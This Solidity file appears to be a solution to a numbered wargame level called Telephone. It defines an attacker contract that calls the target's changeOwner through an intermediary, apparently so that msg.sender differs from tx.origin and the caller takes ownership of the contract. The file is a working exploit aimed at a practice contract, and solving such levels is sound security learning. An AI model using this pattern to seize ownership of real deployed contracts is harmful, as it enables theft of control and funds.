// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./04-Telephone.sol";

contract TelephoneAttack {
    Telephone public victim;

    constructor(address _victim) {
        victim = Telephone(_victim);
    }

    function attack(address _newOwner) public {
        victim.changeOwner(_newOwner);
    }
}
